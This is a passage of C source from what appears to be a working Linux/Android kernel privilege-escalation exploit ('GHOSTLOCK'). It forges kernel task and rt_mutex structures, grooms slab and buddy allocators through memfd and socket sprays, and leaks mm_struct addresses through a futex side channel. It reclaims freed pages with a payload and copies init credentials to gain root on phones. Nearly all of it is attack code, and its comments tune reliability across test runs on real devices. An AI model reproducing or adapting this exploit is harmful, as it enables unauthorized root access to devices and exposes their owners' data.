              *getenv("GHOSTLOCK_FAKE_TASK_FILL")) {
            const uint64_t fsz = FAKE_TASK_PI_BLOCKED_ON_OFF + 0x10;
            for (uint64_t o = 0; o + 8 <= fsz; o += 8)
              put64(p, S_TASK + o, 0xDEAD0000ULL | (o >> 3));
          }
          put32(p, S_TASK + FAKE_TASK_USAGE_OFF, 0x100);
          put32(p, S_TASK + ft_prio_off, FAKE_TASK_PRIO);
          put32(p, S_TASK + ft_nprio_off, FAKE_TASK_PRIO);
          /* task->pi_lock MUST POINT BACK AT THE LOCK.  rt_mutex_adjust_prio_chain()
           * follows the waiter's task and then dereferences task->pi_lock (and
           * asserts top_waiter->lock == task->pi_lock), so a ZERO here is a
           * guaranteed null dereference the moment the chain leaves our stamped
           * waiter -- which is exactly the '@0x0' every shot has been dying on
           * since the walk started reading our own words.  Upstream's crafted
           * task is self-consistent: the task's pi_lock IS the forged lock. */
          put64(p, S_TASK + ft_pi_lock_off, S_LOCKP);
          /* Empty PI waiters avoid tree rebalancing during reinsertion. */
          put64(p, S_TASK + ft_pi_wait_off, 0);
          put64(p, S_TASK + ft_pi_wait_off + 0x08, 0);
          put64(p, S_TASK + ft_tg_off, task_group);
          put64(p, S_TASK + ft_pi_top_off, pi_top_task);
          put64(p, S_TASK + ft_pi_blocked_off, 0);
    }

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (pselect_custom_write >= 2) {
      fill_init_cred_copy(p, tcp ? TCP_CRED_COPY_OFF : CRED_COPY_OFF,
                          payload_base + (tcp ? TCP_CRED_COPY_OFF : CRED_COPY_OFF));
    }
  }
  return 1;
}

/* Pokes one object out of a still-full prepare slab, i.e. one full->partial
 * transition per slab.  __slab_free() routes each of those through
 * put_cpu_partial(s, slab, 1), and put_cpu_partial() drains the whole per-CPU
 * partial list once the accumulated size exceeds s->cpu_partial (6 objects /
 * pages for a 1 KiB object).  __unfreeze_partials() then hands the *empty*
 * entries to discard_slab() and moves the non-empty ones onto the node partial
 * list - which is also what raises n->nr_partial so that a later last-object
 * free can take the `slab_empty` path (it needs n->nr_partial >= min_partial =
 * 5) instead of leaving the slab frozen and empty forever.
 *
 * `off` selects which half of the slabs this call is allowed to consume.  The
 * two calls must use disjoint offsets: a poke only counts while its slab is
 * still full, so a second pass over the same indices is a no-op (the fds are
 * already -1).  Using off=0 before the last free and off=mm_objs_per_slab
 * after it gives the post-close pass 8 genuinely-full slabs to work with. */
static int flush_pcp_burst(const char *tag, struct timespec *t0, size_t off) {
  int poked = 0;
  (void)tag;
  (void)t0;
  for (size_t i = off; i < prepare_ctx.mm_cnt;
       i += 2 * mm_objs_per_slab) {
    if (prepare_ctx.memfds[i] < 0) {
      continue;
    }
    SYSCHK(close(prepare_ctx.memfds[i]));
    prepare_ctx.memfds[i] = -1;
    poked++;
  }
  /* Deliberately silent: the post-close call sits between the target free and
   * the reclaim sends, and printf/fsync there would dirty the page cache and
   * f2fs metadata in the exact window we need to keep allocation-free.  The
   * caller reports the counts once the sends are done. */
  return poked;
}

/* ---------------------------------------------------------------------------
 * WITNESS: is the payload page actually ours?
 *
 * The chain has no check on this anywhere.  `prepare_kernel_page ok` only tests
 * the parity of our own chosen value, so a reclaim that missed looks exactly
 * like one that hit -- the difference surfaces only as a kernel panic inside
 * the walk (rt_mutex_adjust_prio_chain reading a stale mm_struct).  Every miss
 * is therefore fatal, which is why AFU cannot simply be retried.
 *
 * /proc/kpageflags is one 64-bit flag word per PFN, but it needs CAP_SYS_ADMIN,
 * so this runs only when the exploit already has root and it says so when it
 * cannot read it.  It is a DIAGNOSTIC, never a gate: it does not abort a run.
 *
 * A HIT looks like: the frag was taken with alloc_pages(order), so page 0 of
 * the block is KPF_COMPOUND_HEAD; and it must be neither KPF_BUDDY (free) nor
 * KPF_SLAB (still an mm_struct slab page).  Flags: 7=SLAB, 10=BUDDY,
 * 11=MMAP, 12=ANON, 15=COMPOUND_HEAD.
 * ------------------------------------------------------------------------- */
static void verify_payload_page(uintptr_t base) {
  int fd = open("/proc/kpageflags", O_RDONLY);
  if (fd < 0) {
    pr_warning("[verify] /proc/kpageflags: %m (needs root)\n");
    return;
  }
  /* The index into /proc/kpageflags is the ABSOLUTE pfn, and on arm64 the
   * linear map is not identity from physical zero:
   *     __virt_to_phys(va) = (va & ~PAGE_OFFSET) + PHYS_OFFSET
   * with PHYS_OFFSET == memstart_addr == 0x40000000 on dace, and
   * (va & ~PAGE_OFFSET) == va - DIRECT_MAP_BASE for a linear-map address.
   * So the raw page offset is (base - DIRECT_MAP_BASE) >> 12 and the pfn is
   * that PLUS PHYSPFN_OFFSET = 0x40000.  Independent confirmation from this
   * unit: /proc/zoneinfo reports `start_pfn: 262144` (= 0x40000 = 1 GiB >> 12)
   * for the only populated zone, and /proc/self/pagemap reports one of our own
   * anonymous pages at pfn 0xb8652 (2.88 GiB) on a device whose MemTotal is
   * 1774 MB -- only the absolute-pfn reading puts it inside the 1..3 GiB span.
   * Without the offset this read lands one gibibyte of physical away from the
   * page we actually care about, which is why the earlier pagectl run saw a
   * constant 0x100000000 for eleven consecutive indices. */
  unsigned long long pfn0 =
      ((unsigned long long)(base - DIRECT_MAP_BASE) >> 12) +
      (unsigned long long)(P0_PHYS_OFFSET >> 12);
  /* Print a WINDOW, not a single entry.
   *
   * A correct index must show KPF_COMPOUND_HEAD on 4-aligned boundaries inside
   * a reclaimed order-2 block; a constant offset error shows the same signature
   * a few entries away, which is what this window separates for free.  For an
   * mm_struct slab that was never reclaimed the block instead reads
   * KPF_SLAB on every page. */
  pr_info("[verify] window around pfn=%llx (bits: 7=SLAB 10=BUDDY 12=ANON "
          "15=CHEAD 16=CTAIL 20=NOPAGE):\n",
          pfn0);
  for (int d = -4; d <= 6; d++) {
    long long p = (long long)pfn0 + d;
    if (p < 0) continue;
    unsigned long long f = 0;
    if (pread(fd, &f, sizeof f, (off_t)(p * 8)) != (ssize_t)sizeof f) {
      continue;
    }
    pr_info("[verify]   pfn=%llx %c flags=%016llx  slab=%d buddy=%d anon=%d "
            "chead=%d ctail=%d nopage=%d\n",
            (unsigned long long)p, d == 0 ? '*' : ' ', f,
            (int)((f >> 7) & 1), (int)((f >> 10) & 1), (int)((f >> 12) & 1),
            (int)((f >> 15) & 1), (int)((f >> 16) & 1), (int)((f >> 20) & 1));
  }
  close(fd);
}

/* ===========================================================================
 * MOVABLE reclaim stream  [GHOSTLOCK_MOVRECLAIM=<pages>, default 0 = off]
 * ---------------------------------------------------------------------------
 * WHY THIS EXISTS (the mechanism it targets, stated once so it is not
 * re-derived): our reclaim frags come from AF_UNIX skb frags, i.e. GFP_KERNEL
 * order-2 allocations, which are MIGRATE_UNMOVABLE.  A freed slab block whose
 * pageblock still carries MIGRATE_MOVABLE is parked on the *MOVABLE* per-CPU
 * list / buddy list, and no amount of UNMOVABLE frag allocation can ever pop
 * it -- __rmqueue only falls back to another migratetype after the UNMOVABLE
 * free_area is exhausted, and D1's release burst (1040 blocks, ~17 MB) refills
 * exactly those lists one instruction before the target free.  That is the
 * documented AFU failure: geometry perfect, ``target slab discarded'', and the
 * first walk still reading a stale mm_struct (2026-10-01, AFU x6, and the
 * instruction-level decode in work/round76-walk-death-path.md: the walk bails
 * safely iff [node+0x10] is ours).
 *
 * So this stream allocates from the OTHER side: page-cache pages are
 * GFP_HIGHUSER_MOVABLE order-0 allocations, and each one is filled with our
 * payload content and then HELD by the page cache, so it cannot be stolen
 * before the walk.  Order-0 requests reach an order-2 freed block by splitting
 * it in the buddy (2 -> 1+1 -> 0+0), and four consecutive order-0 allocations
 * therefore pick up all four pages of the target block -- provided the block
 * was committed to the buddy rather than parked on a pcp[order-2] list, which
 * is exactly what D1's release does (pcp->count past `high`).
 *
 * HOW CONTENT STAYS CORRECT: file pages 0..3 hold payload[0..16K], i.e. the
 * tile is written repeatedly, and the in-window reads walk file offsets in
 * order 0, 4K, 8K, ...  Every single page read is a fresh allocation (the file
 * was evicted with POSIX_FADV_DONTNEED outside the window, so no read hits the
 * cache twice) carrying the byte-for-byte content that belongs at its tiled
 * offset -- a block grabbed by four consecutive reads therefore ends up holding
 * exactly the payload, node included.
 *
 * TWO BACKENDS (2026-10-01, after the AFU settle gate proved unreachable under
 * real load: 285..4894 pages/s on an unlocked watch, threshold 80):
 *
 *   GHOSTLOCK_MOVRECLAIM=<pages>        memfd backend  (DEFAULT, fast)
 *   GHOSTLOCK_MOVRECLAIM=pc:<pages>     page-cache backend (the original one)
 *
 * The page-cache backend issues one pread() per page, and each of those may
 * touch f2fs and therefore *blocks* -- hundreds of microseconds to
 * milliseconds per page inside the critical window, which is exactly the
 * window we are racing other CPUs for.  The memfd backend keeps the payload in
 * a tmpfs-backed file: a SINGLE write() of N*4096 bytes makes the kernel
 * allocate N shmem pages (GFP_HIGHUSER_MOVABLE, order-0) back to back **on this
 * CPU, inside one syscall, with no I/O at all**, each carrying our bytes.  That
 * is two orders of magnitude less latency for the same page count, and it is
 * the version that can plausibly hold up inside the app later on, where we will
 * never get to demand a quiet device.
 *
 * Both backends hand the allocator the same thing: order-0 MOVABLE pages whose
 * content is the tiled payload, pinned by a live file reference until the walk
 * is over.
 *
 * STATUS 2026-10-01: OFF by default and NOT yet exercised on the device at AFU;
 * BFU (the proven path) never sets GHOSTLOCK_MOVRECLAIM and is untouched.
 * =========================================================================== */
#define MOV_FILE "/data/local/tmp/.gl_mov_payload"
static int mov_fd = -1;          /* page-cache backend */
static int mov_memfd = -1;       /* memfd backend */
static unsigned mov_pages;
static unsigned char *mov_scratch;
static unsigned char *mov_tile;  /* 16 KiB tile of payload, ready before the window */
static unsigned char *mov_buf;   /* tiled payload for the memfd write, built pre-window */

static void mov_stream_arm(const unsigned char *payload) {
  mov_pages = 0;
  int use_page_cache = 0;
  const char *e = getenv("GHOSTLOCK_MOVRECLAIM");
  if (e && *e) {
    const char *v = e;
    if (v[0] == 'p' && v[1] == 'c' && v[2] == ':') {
      use_page_cache = 1;
      v += 3;
    }
    long n = strtol(v, NULL, 0);
    if (n > 0 && n <= 8192) mov_pages = (unsigned)n;
  }
  if (!mov_pages) return;

  /* Build the tile once, before the window: payload[0..16K] is the exact byte
   * image of a whole order-2 block, so a run of four consecutive 4K
   * allocations that happens to split the target block reproduces the payload
   * verbatim. */
  if (!mov_tile) mov_tile = malloc(ORDER_SIZE);
  if (!mov_tile) {
    pr_warning("[mov] no memory; stream disabled\n");
    mov_pages = 0;
    return;
  }
  memcpy(mov_tile, payload, ORDER_SIZE);

  if (!use_page_cache) {
    /* Fast path: anonymous tmpfs file, written in one shot inside the window.
     * The buffer is built HERE (before the window) so the window holds nothing
     * but the write() syscall itself. */
    mov_memfd = (int)syscall(SYS_memfd_create, "glmov", 0);
    if (mov_memfd < 0) {
      pr_warning("[mov] memfd_create failed (%m); stream disabled\n");
      mov_pages = 0;
      return;
    }
    size_t bytes = (size_t)mov_pages * 4096;
    mov_buf = malloc(bytes);
    if (!mov_buf) {
      pr_warning("[mov] no memory for %zu KiB; stream disabled\n", bytes / 1024);
      mov_pages = 0;
      return;
    }
    for (size_t off = 0; off < bytes; off += ORDER_SIZE)
      memcpy(mov_buf + off, mov_tile, ORDER_SIZE);
    pr_info("[mov] memfd stream armed: %u pages (%.0f KiB) in one write\n",
            mov_pages, (double)mov_pages * 4.0);
    return;
  }

  if (mov_fd >= 0) {
    close(mov_fd);
    mov_fd = -1;
  }
  mov_fd = open(MOV_FILE, O_RDWR | O_CREAT | O_TRUNC, 0600);
  if (mov_fd < 0) {
    pr_warning("[mov] open %s failed (%m); stream disabled\n", MOV_FILE);
    mov_pages = 0;
    return;
  }
  mov_scratch = malloc(4096);
  if (!mov_scratch) {
    pr_warning("[mov] no memory; stream disabled\n");
    mov_pages = 0;
    return;
  }
  unsigned blocks = mov_pages / 4 + 1;
  ssize_t wrote = 0;
  for (unsigned i = 0; i < blocks; i++) {
    ssize_t n = write(mov_fd, mov_tile, ORDER_SIZE);
    if (n != (ssize_t)ORDER_SIZE) break;
    wrote += n;
  }
  if (fsync(mov_fd) != 0 || lseek(mov_fd, 0, SEEK_SET) < 0) {
    pr_warning("[mov] fsync/lseek failed (%m); stream disabled\n");
    mov_pages = 0;
    return;
  }
  /* Evict what we just wrote: this frees the page-cache pages (to the MOVABLE
   * lists, harmlessly) and -- the point of the exercise -- guarantees that
   * every in-window pread below is a real allocation, not a cache hit. */
  posix_fadvise(mov_fd, 0, 0, POSIX_FADV_DONTNEED);
  pr_info("[mov] page-cache stream armed: %u pages (%.0f KiB), tile=payload[0..%u]\n",
          mov_pages, (double)wrote / 1024.0, ORDER_SIZE);
}

static int mov_stream_run_inner(void) {
  if (mov_pages == 0) return 0;

  /* ---- memfd backend: ONE write, N MOVABLE shmem pages, no I/O ---------- */
  if (mov_memfd >= 0 && mov_buf) {
    size_t bytes = (size_t)mov_pages * 4096;
    ssize_t n = write(mov_memfd, mov_buf, bytes);
    if (n <= 0) return 0;
    return (int)((size_t)n / 4096);
  }

  /* ---- page-cache backend ---------------------------------------------- */
  if (mov_fd < 0 || !mov_scratch) return 0;
  unsigned done = 0;
  for (unsigned i = 0; i < mov_pages; i++) {
    ssize_t n = pread(mov_fd, mov_scratch, 4096, (off_t)i * 4096);
    if (n != 4096) break;
    done++;
  }
  return (int)done;
}

/* Timed wrapper.  clock_gettime() is a vDSO call -- pure user space, no kernel
 * entry -- so it is safe inside the stamp window (unlike pr_info(), which is
 * why the number is only reported later, in the reclaim summary).  In-window
 * microseconds are the metric that decides who wins the race against the
 * unlocked device's own allocation churn, so it is worth measuring rather than
 * arguing about: 2026-10-01, AFU load is 285..4894 pages/s. */
static long mov_run_ns;
static int mov_stream_run(void) {
  if (mov_pages == 0) return 0;
  struct timespec t0, t1;
  clock_gettime(CLOCK_MONOTONIC, &t0);
  int n = mov_stream_run_inner();
  clock_gettime(CLOCK_MONOTONIC, &t1);
  mov_run_ns = (t1.tv_sec - t0.tv_sec) * 1000000000L + (t1.tv_nsec - t0.tv_nsec);
  return n;
}

uintptr_t prepare_kernel_page(void) {
  struct timespec t_spray;
  clock_gettime(CLOCK_MONOTONIC, &t_spray);
  resolve_mm_slab_order();
  diag_snap("A0 baseline");
  close_reclaim_sockets();
  /* Release the PREVIOUS stage's pinning too.
   *
   * Upstream's prepare_kernel_page() opens with these exact two calls:
   *     close_reclaim_sockets();
   *     cleanup_page_prepare_state();
   * and says why: "Keeping the final post-spray memfd pinned leaked one
   * mm_struct per stage and progressively poisoned later sprays."
   *
   * This port only ever called close_reclaim_sockets() here, and only reached
   * cleanup_page_prepare_state() on the FAILURE paths further down -- so on a
   * SUCCESSFUL prepare the ctx childs/memfds arrays were overwritten by the
   * next prepare_ctxs() without their fds ever being closed.  Every stage
   * therefore left the previous stage's memfds pinned (one leaked mm_struct per
   * stage), which is exactly the "first write lands, the next one always misses"
   * signature measured on 2026-10-06: W1 (first prepare) won, W2 cred (second
   * prepare, poisoned by W1) always missed with a stale mm_struct still sitting
   * in the page.
   *
   * free_ctx_storage() NULLs the pointers and zeroes mm_cnt, so this stays safe
   * to call again from the failure paths (free(NULL) + a zero-length loop). */
  cleanup_page_prepare_state();
  mm_objs_per_slab = ORDER_SIZE / mm_struct_sz();
  prepare_ctxs();
  pr_info("[spray] geometry slab_order=%u slab=%zu objs_per_slab=%zu "
          "frag=%zu send=%zu (pre/post=%zu spray=%zu prepare=%zu)\n",
          MM_SLAB_ORDER, (size_t)ORDER_SIZE, mm_objs_per_slab,
          (size_t)SKB_FRAG_SIZE, (size_t)SKB_SEND_SIZE, pre_ctx.mm_cnt,
          spray_ctx.mm_cnt, prepare_ctx.mm_cnt);

  skb_buf = malloc(SKB_SEND_SIZE);
  memset(skb_buf, 0x41, SKB_SEND_SIZE);

  /* D1 (historical): the original form of this knob drained the UNMOVABLE
   * order-2 pool before the spray and kept it drained for the whole window, on
   * the theory that slab pages forced through __rmqueue_fallback() would come
   * from a pageblock relabelled UNMOVABLE.  Status as of 2026-10-01:
   * PRESTEAL=0 still roots at BFU, PRESTEAL=1 is the BFU-proven default, and
   * neither shape fixes AFU -- so D1 is unproven in both directions.  Do not
   * read it as load-bearing, and do not delete it without re-running BFU.
   * Mode 2 below is the revised reading of the same mechanism; see D4. */
  /* GHOSTLOCK_PRESTEAL — one knob, three shapes:
   *   0 = off (upstream ships no equivalent).
   *   1 = HOLD: take the ~1040 order-2 frag blocks before the spray and keep
   *       them out of the allocator until one instruction before the target
   *       free.  Historical default; BFU-proven (but see D4 below).
   *   2 = SEED: take the same blocks and release them again *before the first
   *       mm_struct slab is allocated*.
   *
   * SEE D1 (mode 1) AND D4 (mode 2) IN THE PORT DEVIATION LEDGER.
   *
   * D4 is the mechanism the failure actually points at.  Both AFU failures so
   * far (PRESTEAL=1 and PRESTEAL=0) die in the first walk with the payload page
   * still holding a live mm_struct, i.e. the reclaim never owned it.  The
   * reclaim allocates order-2 MIGRATE_UNMOVABLE skb frags, and a freed page is
   * filed on the per-CPU list of *its pageblock's* migratetype
   * (free_unref_page_prepare() -> get_pfnblock_migratetype()), so the handoff
   * can only win while the target slab page lives in a pageblock that is
   * marked UNMOVABLE.  A slab allocation gets an UNMOVABLE pageblock for free
   * exactly when it is served from free_list[UNMOVABLE][2] -- the pageblock of
   * anything on that list is UNMOVABLE by construction.  Only when the
   * allocator has to go through __rmqueue_fallback() does the pageblock become
   * a bet: steal_suitable_fallback() relabels the stolen block only if
   * free_pages + alike_pages >= pageblock_nr_pages/2, and on a machine with
   * 9878 free pages left (measured at AFU) pageblocks are too full for that
   * to be relied on.
   *
   * Mode 1 makes this strictly worse at AFU, not better: it deliberately
   * empties free_list[UNMOVABLE][2] for the whole spray, so the mm_struct slab
   * page FOR THE LEAK CHILD -- the very page the rest of the run depends on --
   * is forced through the fallback bet.  Mode 2 turns it around: the burst is
   * allocated (which steals and relabels pageblocks to UNMOVABLE) and then
   * released, so the slab allocation finds a stocked UNMOVABLE order-2 list and
   * takes a block whose pageblock is UNMOVABLE with certainty.
   *
   * Falsifiable prediction: if this is right, AFU + PRESTEAL=2 should root (or
   * at least the kpageflags witness should report the payload page as ours),
   * while AFU + PRESTEAL=1 keeps failing.  If PRESTEAL=2 changes nothing, the
   * pageblock migratetype is not the deciding variable and this comment is
   * wrong. */
  int use_presteal = 1;
  {
    const char *e = getenv("GHOSTLOCK_PRESTEAL");
    if (e && *e) {
      use_presteal = atoi(e);
    }
  }
  struct iovec pk_iov;
  memset(&pk_iov, 0, sizeof(pk_iov));
  pk_iov.iov_base = skb_buf;
  pk_iov.iov_len = SKB_SEND_SIZE;
  int presteal_held = 0;
  int presteal_seed = 0;

  /* GHOSTLOCK_BALLOON_MB: hold N MB of anonymous memory for the whole run.
   *
   * Why this exists (2026-10-01).  /proc/pagetypeinfo read as root at BFU:
   *   pageblock_order = 10 (4 MB!), Unmovable free by order
   *   2934/2111/1284/594/574/216/54/11/4/5/7
   * -- i.e. a healthy pile of BIG free blocks of every migratetype.  Holding
   * even 3900 order-2 blocks (61 MB, far more than the whole Unmovable free
   * pool) does NOT break the reclaim at BFU: __rmqueue_fallback() still finds a
   * large free block, and because current_order >= pageblock_order it takes the
   * whole thing and change_pageblock_range() relabels it Unmovable, so the slab
   * allocation still lands in an UNMOVABLE pageblock.
   *
   * At AFU the free memory is fragmented (measured: only order 0..3 blocks of
   * any size), so that self-healing path is gone and a stolen pageblock is
   * relabelled only if free_pages + alike_pages >= 512 of its 1024 pages --
   * which a fragmented machine never satisfies.
   *
   * So the balloon is the instrument that reproduces the AFU condition on a
   * machine whose /proc/kpageflags we can still read: anonymous memory is
   * MOVABLE and the buddy hands out the largest blocks first, so holding a few
   * hundred MB removes exactly the big blocks that make fallback safe, leaving
   * a free pool comparable to AFU's.  Prediction to falsify: balloon + drain ->
   * the kpageflags witness reports the payload page as NOT ours (KPF_BUDDY)
   * while the target slab is still correctly discarded. */
  {
    const char *b = getenv("GHOSTLOCK_BALLOON_MB");
    if (b && *b) {
      long mb = atol(b);
      if (mb > 0) {
        size_t sz = (size_t)mb << 20;
        void *p = mmap(NULL, sz, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p != MAP_FAILED) {
          memset(p, 0x5a, sz);   /* fault every page in and keep it */
          g_balloon = p;
          g_balloon_sz = sz;
          pr_info("[spray] balloon: %ld MB held resident (movable)\n", mb);
        } else {
          pr_warning("[spray] balloon: mmap %ld MB failed: %m\n", mb);
        }
      }
    }
  }
  /* ---- BALLOON, RELEASED BEFORE THE SLAB ALLOCATION ----------------------
   *
   * The ledger introduced GHOSTLOCK_BALLOON_MB to REPRODUCE the AFU condition
   * (hold anonymous memory -> the big free blocks go away -> fallback can no
   * longer relabel a stolen pageblock).  At AFU that condition is already
   * there, and the thing that would help is the mirror image:
   *
   *   steal_suitable_fallback() relabels a stolen pageblock only while
   *   free_pages + alike_pages >= pageblock_nr_pages/2 -- 512 of its 1024
   *   pages.  A fragmented AFU machine never satisfies that, so the mm_struct
   *   slab that becomes our target gets a pageblock of some OTHER migratetype,
   *   and when the slab is later discarded its 4 pages are filed on THAT type's
   *   list (free_unref_page_prepare -> get_pfnblock_migratetype) where our
   *   MIGRATE_UNMOVABLE frag allocations can never pop them.  That is exactly
   *   the +0x4b8 signature the fresh AFU batches show, 7 times out of 7.
   *
   * So: allocate the balloon early (while large blocks still exist), then
   * munmap it immediately BEFORE the mm_struct slabs are allocated.  Freeing
   * several megabytes of anonymous memory returns a large, near-empty
   * pageblock run to the MOVABLE lists -- and a near-empty pageblock DOES
   * satisfy the >=half-free test, so the slab allocation's fallback can now
   * relabel it UNMOVABLE.  The target slab then lives in an UNMOVABLE
   * pageblock by construction, and the handoff works the way D4 describes.
   *
   * Opt-in (GHOSTLOCK_BALLOON_RELEASE=1), because it is a hypothesis about the
   * AFU failure and not a measured fix yet.
   *
   * Falsifiable prediction: at AFU, with the same PAIRS/PRESTEAL, releasing the
   * balloon before the slab allocation should (a) stop the +0x4b8 class from
   * being 7/7, and (b) show up in the DIAG=2 witness as a HIT rather than a
   * live mm_struct on the stages that run after W2.  If the crash site does not
   * move at all, pageblock migratetype is NOT the deciding variable at AFU and
   * this comment is wrong. */
  {
    const char *r = getenv("GHOSTLOCK_BALLOON_RELEASE");
    if (r && *r && strcmp(r, "0") != 0 && g_balloon) {
      unsigned long free_before = meminfo_kb("MemFree");
      if (munmap(g_balloon, g_balloon_sz) == 0) {
        pr_info("[spray] balloon RELEASED before the slab allocation: %zu MB "
                "(MemFree %lu -> %lu kB)\n", g_balloon_sz >> 20, free_before,
                meminfo_kb("MemFree"));
      } else {
        pr_warning("[spray] balloon release failed: %m\n");
      }
      g_balloon = NULL;
      g_balloon_sz = 0;
    }
  }
  if (use_presteal == 2) {
    int n = presteal_pool(1, &pk_iov);
    int p = presteal_pool(0, &pk_iov);
    presteal_seed = n;
    pr_info("[spray] UNMOVABLE seed: allocated %d order-%u blocks then "
            "released %d pairs BEFORE the first slab alloc (presteal=2)\n",
            n, MM_SLAB_ORDER, p);
  } else if (use_presteal == 1) {
    presteal_held = presteal_pool(1, &pk_iov);
    /* The GHOSTLOCK_PRESTEAL_HOLD arm MUST be readable from the run's own log.
     * Both arms print the same rel_pairs=, because the holding release happens
     * after the reclaim and the default release happens before the target free,
     * and the field is assigned on both paths -- so the switch was previously
     * unverifiable, and an A/B on it would have been a guess.  Read it here, on
     * the loading side of the spray, i.e. far away from the free->reclaim
     * window (a print inside that window allocates and destroys the ordering
     * the shaping free just established). */
    const char *h = getenv("GHOSTLOCK_PRESTEAL_HOLD");
    int pt_hold = (h && *h && strcmp(h, "0") != 0) ? 1 : 0;
    pr_info("[spray] order-%u pool: held %d frag blocks across %d pairs "
            "(presteal=1 hold_through=%d)\n", MM_SLAB_ORDER, presteal_held,
            presteal_pairs, pt_hold);
  }

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    prepare_ctx.childs[i] = clone_child();
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
  }

  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }

  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  diag_snap("A1 prepare+spray");
  ks = kernelsnitch_setup(
      mm_struct_sz(), MM_SLAB_ORDER, cpu_count, KSNITCH_COLLISIONS, 0);
  pr_info("[spray] mm spray + kernelsnitch ready (cpu=%d) +%lldms\n",
          cpu_count, ms_since(&t_spray));

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.childs[i] = clone_child();
  }
  child_leak = clone_leak_child();
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.childs[i] = clone_child();
  }
  diag_snap("A2 window");

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  }
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  }
  diag_snap("A3 window pinned");

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    kill_child(pre_ctx.childs[i]);
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    kill_child(post_ctx.childs[i]);
  }
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    kill_child(spray_ctx.childs[i]);
  }
  pr_info("[spray] finding futex collisions... +%lldms\n",
          ms_since(&t_spray));
  {
    struct timespec t_wait;
    clock_gettime(CLOCK_MONOTONIC, &t_wait);
    int leak_status = 0;
    pid_t wp = 0;
    long long last_beat = 0;
    for (;;) {
      wp = waitpid(child_leak, &leak_status, WNOHANG);
      if (wp == child_leak) {
        break;
      }
      if (wp < 0) {
        pr_warning("waitpid leak child: %m\n");
        break;
      }
      long long waited = ms_since(&t_wait);
      if (waited >= 60000) {
        pr_warning("leak child stuck >60s, killing it\n");
        kill(child_leak, SIGKILL);
        waitpid(child_leak, NULL, 0);
        break;
      }
      if (waited - last_beat >= 2000) {
        size_t scan_done = ks->scan_done;
        size_t scan_total = ks->total_futexes;
        if (scan_done > scan_total) scan_done = scan_total;
        size_t scan_id = (scan_done * 4096) | ((scan_done * 8) % 4096);
        if (scan_id > (size_t)FUTEX_SZ) scan_id = (size_t)FUTEX_SZ;
        pr_info("[spray]   still finding collisions (%llds) %zu%% "
                "(futex 0x%zx/0x%zx)...\n",
                waited / 1000,
                scan_total ? scan_done * 100 / scan_total : 0,
                scan_id, (size_t)FUTEX_SZ);
        last_beat = waited;
      }
      usleep(50000);
    }
    if (wp == child_leak &&
        (!WIFEXITED(leak_status) || WEXITSTATUS(leak_status) != 0)) {
      pr_warning("leak child exit status=%d\n", leak_status);
    }
  }
  if (!kernelsnitch_found_collisions(ks)) {
    pr_warning("[spray] futex collisions not found\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  pr_info("[spray] futex collisions found +%lldms\n",
          ms_since(&t_spray));
  kernelsnitch_bruteforce(ks);
  pr_info("[spray] mm_struct leaked=0x%zx +%lldms\n",
          (size_t)ks->mm_struct, ms_since(&t_spray));
  uintptr_t leaked = ks->mm_struct;
  /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
  leaked |= (uintptr_t)0xf << 56;
  last_mm_struct = leaked;
  /* mm_structs live in the direct map.  The bound is the *measured* one: see
   * apply_iomem_cache(), which narrows g_direct_map_end from the built-in
   * 48 GiB to 2 * dram.  With the loose bound a false collision sailed through
   * and the walk took a paging fault 26.7 GiB into the direct map on a unit
   * with 1.8 GiB of DRAM (2026-09-30, app at BFU). */
  if (leaked == (uintptr_t)-1 ||
      leaked < KERNELSNITCH_IDENTITY_START ||
      leaked + ORDER_SIZE > g_direct_map_end) {
    pr_warning("KernelSnitch mm_struct leak failed\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  uintptr_t base = leaked & ~(ORDER_SIZE - 1);
  pr_info("[spray] leaked=%016zx slab_base=%016zx frag_order=%u\n",
          (size_t)leaked, (size_t)base, MM_SLAB_ORDER);
  if (!prepare_skb_payload(base)) {
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  /* Arm the MOVABLE side channel now, while the payload bytes are final and
   * while we are still outside the critical window (the file write, fsync and
   * fadvise are all deep syscalls and must not land between the free and the
   * reclaim).  See the MOVABLE reclaim stream block above. */
  mov_stream_arm(skb_buf);

  /* Every reclaim socketpair is created *before* the first free, on purpose:
   * socketpair() pulls a unix_sock + inode + file out of their caches, and all
   * of those caches borrow pages from the same buddy/PCP pools as mm_struct.
   * Doing it after close(memfd_leak) would risk consuming the exact order-2
   * block we are trying to catch. */
  int sndbuf = 1 << 20;
  reclaim_pairs = reclaim_pair_count();
  for (int p = 0; p < reclaim_pairs; p++) {
    reclaim_sv[p][0] = -1;
    reclaim_sv[p][1] = -1;
  }
